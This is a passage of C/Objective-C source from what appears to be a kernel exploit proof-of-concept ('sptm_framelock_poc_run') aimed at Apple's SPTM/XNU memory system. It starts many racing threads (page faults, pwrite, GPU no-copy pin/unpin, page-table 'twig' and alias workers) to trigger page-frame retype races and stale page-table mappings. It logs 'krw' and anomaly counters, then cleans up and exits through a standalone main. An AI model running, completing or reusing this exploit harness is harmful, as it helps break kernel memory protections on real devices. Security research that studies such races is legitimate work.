        // against a concurrent pmap_enter/fault in the same leaf table.
        static struct fl_barrier pairBar[4];
        static struct twig_pair_ctx pairCtx[8];
        for (int k = 0; k < 4; k++) {
            fl_barrier_init(&pairBar[k], 2);
            for (int role = 0; role < 2; role++) {
                struct twig_pair_ctx *c = &pairCtx[k * 2 + role];
                c->offset_fault = (size_t)k * gTwigSpan;
                c->offset_remove = (size_t)k * gTwigSpan + gPageSize;
                c->seed = (unsigned)(k * 2 + role + 1);
                c->role = role;
                c->barrier = &pairBar[k];
                pthread_create(&threads[nthreads++], NULL, twig_pair_worker,
                               c);
            }
        }
        (void)debugFocused; (void)actx0; (void)actx1; (void)tctx;
        (void)gctx; (void)nctx; (void)fgctx; (void)fctx;
    } else if (debugFocused) {
        // Focus all cores on the v20 debug retype race: 4 fault workers,
        // 2 pwrite workers, and 2 GPU no-copy pin/unpin workers over the same
        // debug-flagged file pages.
        if (gMTLDevice) {
            for (int k = 0; k < 4; k++)
                pthread_create(&threads[nthreads++], NULL, debug_fault_worker,
                               NULL);
            for (int k = 0; k < 2; k++)
                pthread_create(&threads[nthreads++], NULL, debug_pwrite_worker,
                               NULL);
            for (int k = 0; k < 2; k++)
                pthread_create(&threads[nthreads++], NULL, debug_gpu_worker,
                               &fgctx[k]);
            if (gFLGMMU)
                pthread_create(&threads[nthreads++], NULL, debug_raw_worker,
                               NULL);
        } else {
            for (int k = 0; k < 4; k++)
                pthread_create(&threads[nthreads++], NULL, debug_fault_worker,
                               NULL);
            for (int k = 0; k < 2; k++)
                pthread_create(&threads[nthreads++], NULL, debug_pwrite_worker,
                               NULL);
        }
        pthread_create(&threads[nthreads++], NULL, debug_phase_worker, NULL);
        (void)actx0; (void)actx1; (void)tctx; (void)gctx; (void)nctx;
        (void)fctx;
    } else {
        pthread_create(&threads[nthreads++], NULL, alias_worker, &actx0);
        pthread_create(&threads[nthreads++], NULL, alias_worker, &actx1);
        if (gPTBase) {
            for (int k = 0; k < 4; k++)
                pthread_create(&threads[nthreads++], NULL, twig_worker,
                               &tctx[k]);
        }
        // The signed-page RX/RW read-fault workers were proven not to retype
        // (frameType stayed XNU_USER_EXEC), so they are not launched anymore.
        (void)fctx;
        if (gMTLDevice) {
            for (int k = 0; k < 2; k++)
                pthread_create(&threads[nthreads++], NULL, gpu_churn_worker,
                               &gctx[k]);
            if (gFL_GPUArena) {
                for (int k = 0; k < 2; k++)
                    pthread_create(&threads[nthreads++], NULL, nocopy_gpu_worker,
                                   &nctx[k]);
            }
        }
    }

#endif /* !SPTM_FRAMELOCK_DEBUG_RACE */
    int ticks = (seconds > 0 ? seconds : 1) * 10;
#if SPTM_FRAMELOCK_PROBE_ONLY && !SPTM_FRAMELOCK_DEBUG_RACE
    ticks = 0;
    fl_log("v1.11 probe-only: skipping 30s race loop");
#endif
    for (int tick = 0; tick < ticks && !atomic_load(&gFL_Stop); tick++) {
        usleep(100000);
        fl_krw_check_file_ptes();
        if ((tick + 1) % 10 == 0) {
            fl_log("iters alias=%lu twig=%lu gpu=%lu nocopy=%lu reclaim=%lu "
                   "dfault=%lu dbus=%lu dpwrite=%lu dgpu=%lu dcyc=%lu "
                   "graw=%lu gmagic=%lu gzero=%lu gother=%lu gstale=%lu "
                   "gdealloc=%lu helpers=%lu reuse=%lu/%lu l3hit=%lu datahit=%lu "
                   "pte_ok=%lu/%lu anomalies=%lu",
                   atomic_load(&gFL_Iters[0]), atomic_load(&gFL_Iters[1]),
                   atomic_load(&gFL_Iters[3]),
                   atomic_load(&gFL_NoCopyIters),
                   atomic_load(&gFL_NoCopyReclaims),
                   atomic_load(&gFL_DebugFaultIters),
                   atomic_load(&gFL_DebugSignalHits),
                   atomic_load(&gFL_DebugPwriteIters),
                   atomic_load(&gFL_DebugGpuIters),
                   atomic_load(&gFL_DebugPhaseCycles),
                   atomic_load(&gFL_RawProbes),
                   atomic_load(&gFL_RawMagic),
                   atomic_load(&gFL_RawZero),
                   atomic_load(&gFL_RawOther),
                   atomic_load(&gFL_RawStale),
                   atomic_load(&gFL_GpuDeallocs),
                   fl_helper_total_iters(),
                   atomic_load(&gFL_ReuseValid),
                   atomic_load(&gFL_ReuseChecks),
                   atomic_load(&gFL_ReuseL3Hits),
                   atomic_load(&gFL_ReuseDataHits),
                   gFL_PteValid, gFL_PteChecks,
                   atomic_load(&gFL_Anomalies));
#if defined(SPTM_FRAMELOCK_DEBUG_RACE) && SPTM_FRAMELOCK_DEBUG_FSWEEP
            fl_log("v1.11 fsweep: iters=%lu delay_ns=%lld pwrite_ok=%lu "
                   "fault_ok=%lu fsigbus=%lu prime_ok=%lu prime_fail=%lu "
                   "ok_max_ns=%lld fail_min_ns=%lld stale_cand=%lu "
                   "stale_mid=%lu early_post=%lu ok_dmax_ns=%lld "
                   "fail_dmin_ns=%lld ok_late=%lu anomalies=%lu",
                   atomic_load(&gFL_FsIters),
                   (long long)atomic_load(&gFL_FsDelayNs),
                   atomic_load(&gFL_FsPwriteOk),
                   atomic_load(&gFL_FsFaultOk),
                   atomic_load(&gFL_FsFaultSigbus),
                   atomic_load(&gFL_FsPrimeOk),
                   atomic_load(&gFL_FsPrimeFail),
                   atomic_load(&gFL_FsPrimeOkMaxNs),
                   atomic_load(&gFL_FsPrimeFailMinNs),
                   atomic_load(&gFL_FsStaleCand),
                   atomic_load(&gFL_FsStaleMid),
                   atomic_load(&gFL_FsEarlyPost),
                   atomic_load(&gFL_FsOkDeltaMax),
                   atomic_load(&gFL_FsFailDeltaMin),
                   atomic_load(&gFL_FsOkLate),
                   atomic_load(&gFL_Anomalies));
            {
                static int fs_dump = 0;
                if ((fs_dump++ % 5) == 0) {
                    for (int b = 0; b < FL_FS_BUCKETS; b++) {
                        unsigned long o = atomic_load(&gFL_FsBOk[b]);
                        unsigned long f = atomic_load(&gFL_FsBFail[b]);
                        unsigned long st = atomic_load(&gFL_FsBStale[b]);
                        if (o || f || st)
                            fl_log("v1.11 bucket %d-%dus: ok=%lu fail=%lu "
                                   "stale=%lu", b, b + 1, o, f, st);
                    }
                }
            }
#elif defined(SPTM_FRAMELOCK_DEBUG_RACE) && SPTM_FRAMELOCK_DEBUG_DMAP
            fl_log("v1.11 dmap: iters=%lu delay_ns=%lld fault=%lu fsigbus=%lu "
                   "pwrite_ok=%lu prime_ok=%lu prime_fail=%lu stale_cand=%lu "
                   "anomalies=%lu",
                   atomic_load(&gFL_DmapIters),
                   (long long)atomic_load(&gFL_DmapDelayNs),
                   atomic_load(&gFL_DmapFaultOk),
                   atomic_load(&gFL_DmapFaultSigbus),
                   atomic_load(&gFL_DmapPwriteOk),
                   atomic_load(&gFL_DmapPrimeOk),
                   atomic_load(&gFL_DmapPrimeFail),
                   atomic_load(&gFL_DmapStaleCand),
                   atomic_load(&gFL_Anomalies));
#elif defined(SPTM_FRAMELOCK_DEBUG_RACE) && SPTM_FRAMELOCK_DEBUG_V53
            fl_log("v1.11 v53race: pwrite=%lu refault=%lu sigbus=%lu gpu=%lu "
                   "prime_ok=%lu prime_fail=%lu changed=%lu restored=%lu "
                   "anomalies=%lu",
                   atomic_load(&gFL_V53PwriteOk),
                   atomic_load(&gFL_V53RefaultOk),
                   atomic_load(&gFL_V53Sigbus),
                   atomic_load(&gFL_V53GpuIters),
                   atomic_load(&gFL_V53PrimeOk),
                   atomic_load(&gFL_V53PrimeFail),
                   atomic_load(&gFL_V53Changed),
                   atomic_load(&gFL_V53Restored),
                   atomic_load(&gFL_Anomalies));
#elif defined(SPTM_FRAMELOCK_DEBUG_RACE) && SPTM_FRAMELOCK_DEBUG_SWEEP
            fl_log("v1.11 sweep: iters=%lu delay_ns=%lld refault=%lu sigbus=%lu "
                   "prime_ok=%lu prime_fail=%lu stale_cand=%lu anomalies=%lu",
                   atomic_load(&gFL_SweepIters),
                   (long long)atomic_load(&gFL_SweepDelayNs),
                   atomic_load(&gFL_SweepRefaultOk),
                   atomic_load(&gFL_SweepSigbus),
                   atomic_load(&gFL_SweepPrimeOk),
                   atomic_load(&gFL_SweepPrimeFail),
                   atomic_load(&gFL_SweepStaleCand),
                   atomic_load(&gFL_Anomalies));
            {
                static int dump_count = 0;
                if ((dump_count++ % 5) == 0) {
                    for (int b = 0; b < FL_SWEEP_BUCKETS; b++) {
                        unsigned long r = atomic_load(&gFL_SweepBRefault[b]);
                        unsigned long sgb = atomic_load(&gFL_SweepBSigbus[b]);
                        unsigned long po = atomic_load(&gFL_SweepBPrimeOk[b]);
                        unsigned long pf = atomic_load(&gFL_SweepBPrimeFail[b]);
                        unsigned long st = atomic_load(&gFL_SweepBStale[b]);
                        if (r || sgb || po || pf || st)
                            fl_log("v1.11 bucket %d-%dus: refault=%lu sigbus=%lu "
                                   "prime_ok=%lu prime_fail=%lu stale=%lu",
                                   b, b + 1, r, sgb, po, pf, st);
                    }
                }
            }
#elif defined(SPTM_FRAMELOCK_DEBUG_RACE)
            fl_log("v1.11 post-retype: iters=%lu refault=%lu sigbus=%lu "
                   "prime_ok=%lu prime_fail=%lu write_ok=%lu changed=%lu "
                   "restored=%lu anomalies=%lu",
                   atomic_load(&gFL_PostRetypeIters),
                   atomic_load(&gFL_PostRetypeRefaultOk),
                   atomic_load(&gFL_PostRetypeSigbus),
                   atomic_load(&gFL_PostRetypePrimeOk),
                   atomic_load(&gFL_PostRetypePrimeFail),
                   atomic_load(&gFL_PostRetypeWritesOk),
                   atomic_load(&gFL_PostRetypeChanged),
                   atomic_load(&gFL_PostRetypeRestored),
                   atomic_load(&gFL_Anomalies));
#elif defined(SPTM_FRAMELOCK_UNPIN_RACE)
            fl_log("v1.11 unpin: gpu=%lu deallocs=%lu canary=%lu bad=%lu "
                   "fault_hits=%lu recycle=%lu/%lu/%lu anomalies=%lu",
                   atomic_load(&gFL_V64Attempts),
                   atomic_load(&gFL_V64Deallocs),
                   atomic_load(&gFL_CanaryIters),
                   atomic_load(&gFL_CanaryBad),
                   atomic_load(&gFL_CanaryFaultHits),
                   atomic_load(&gFL_RecycleAnonToLeaf),
                   atomic_load(&gFL_RecycleAnonToData),
                   atomic_load(&gFL_RecycleLeafToAnon),
                   atomic_load(&gFL_Anomalies));
#elif !defined(SPTM_FRAMELOCK_TWIG_ONLY)
            fl_log("v1.11 dbg: attempts=%lu pwrite=%lu refault=%lu duringgpu=%lu "
                   "sigbus=%lu gpu=%lu primeok=%lu primefail=%lu "
                   "gpuwrite=%lu changed=%lu win=%lu restored=%lu",
                   atomic_load(&gFL_DbgRetypeIters),
                   atomic_load(&gFL_DbgPwriteOk),
                   atomic_load(&gFL_DbgRefaultOk),
                   atomic_load(&gFL_DbgRefaultDuringGpu),
                   atomic_load(&gFL_DbgSigbus),
                   atomic_load(&gFL_DbgGpuIters),
                   atomic_load(&gFL_DbgPrimeOk),
                   atomic_load(&gFL_DbgPrimeFail),
                   atomic_load(&gFL_DbgGpuWritesOk),
                   atomic_load(&gFL_DbgGpuChanged),
                   atomic_load(&gFL_DbgWinChanged),
                   atomic_load(&gFL_DbgGpuRestored));
            fl_stale_log_stats();
#else
            fl_log("v1.11 canary: cycles=%lu bad=%lu fault_hits=%lu anomalies=%lu",
                   atomic_load(&gFL_CanaryIters),
                   atomic_load(&gFL_CanaryBad),
                   atomic_load(&gFL_CanaryFaultHits),
                   atomic_load(&gFL_Anomalies));
#endif
        }
        fl_krw_sample_twigs();
    }

    atomic_store(&gFL_Stop, 1);
    if (gFL_HelperShared)
        atomic_store_explicit(&gFL_HelperShared->stop, 1, memory_order_release);
    for (int i = 0; i < nthreads; i++) pthread_join(threads[i], NULL);

    fl_krw_cleanup_debug_race();
    if (fds[0] >= 0) close(fds[0]);
    if (fds[1] >= 0) close(fds[1]);
    if (gFL_SignedFileFd >= 0) {
        close(gFL_SignedFileFd);
        gFL_SignedFileFd = -1;
    }
    if (gPTBase) munmap(gPTBase, gPTSpan);
    gPTBase = NULL;
    if (gFL_GPUArena) {
        munmap(gFL_GPUArena, 16u * gPageSize);
        gFL_GPUArena = NULL;
    }
    gMTLDevice = nil;

    unsigned long anomalies = atomic_load(&gFL_Anomalies);
    fl_stale_log_stats();
    fl_log("done: alias=%lu twig=%lu gpu=%lu nocopy=%lu reclaim=%lu "
           "dfault=%lu dbus=%lu dpwrite=%lu dgpu=%lu dcyc=%lu "
           "graw=%lu gmagic=%lu gzero=%lu gother=%lu gstale=%lu "
           "gdealloc=%lu helpers=%lu reuse=%lu/%lu l3hit=%lu datahit=%lu miss_slot=%lu "
           "miss_twig=%lu anomalies=%lu",
           atomic_load(&gFL_Iters[0]), atomic_load(&gFL_Iters[1]),
           atomic_load(&gFL_Iters[3]),
           atomic_load(&gFL_NoCopyIters),
           atomic_load(&gFL_NoCopyReclaims),
           atomic_load(&gFL_DebugFaultIters),
           atomic_load(&gFL_DebugSignalHits),
           atomic_load(&gFL_DebugPwriteIters),
           atomic_load(&gFL_DebugGpuIters),
           atomic_load(&gFL_DebugPhaseCycles),
           atomic_load(&gFL_RawProbes),
           atomic_load(&gFL_RawMagic),
           atomic_load(&gFL_RawZero),
           atomic_load(&gFL_RawOther),
           atomic_load(&gFL_RawStale),
           atomic_load(&gFL_GpuDeallocs),
           fl_helper_total_iters(),
           atomic_load(&gFL_ReuseValid),
           atomic_load(&gFL_ReuseChecks),
           atomic_load(&gFL_ReuseL3Hits),
           atomic_load(&gFL_ReuseDataHits),
           atomic_load(&gFL_ReuseMissSlot),
           atomic_load(&gFL_ReuseMissTwig), anomalies);
    gFL_Logger = NULL;
    return (int)anomalies;
}

#ifdef SPTM_FRAMELOCK_STANDALONE
int main(int argc, char **argv)
{
    @autoreleasepool {
        int seconds = argc > 1 ? atoi(argv[1]) : 30;
        if (seconds <= 0) seconds = 30;
        return sptm_framelock_poc_run(NULL, seconds);
    }
}
#endif
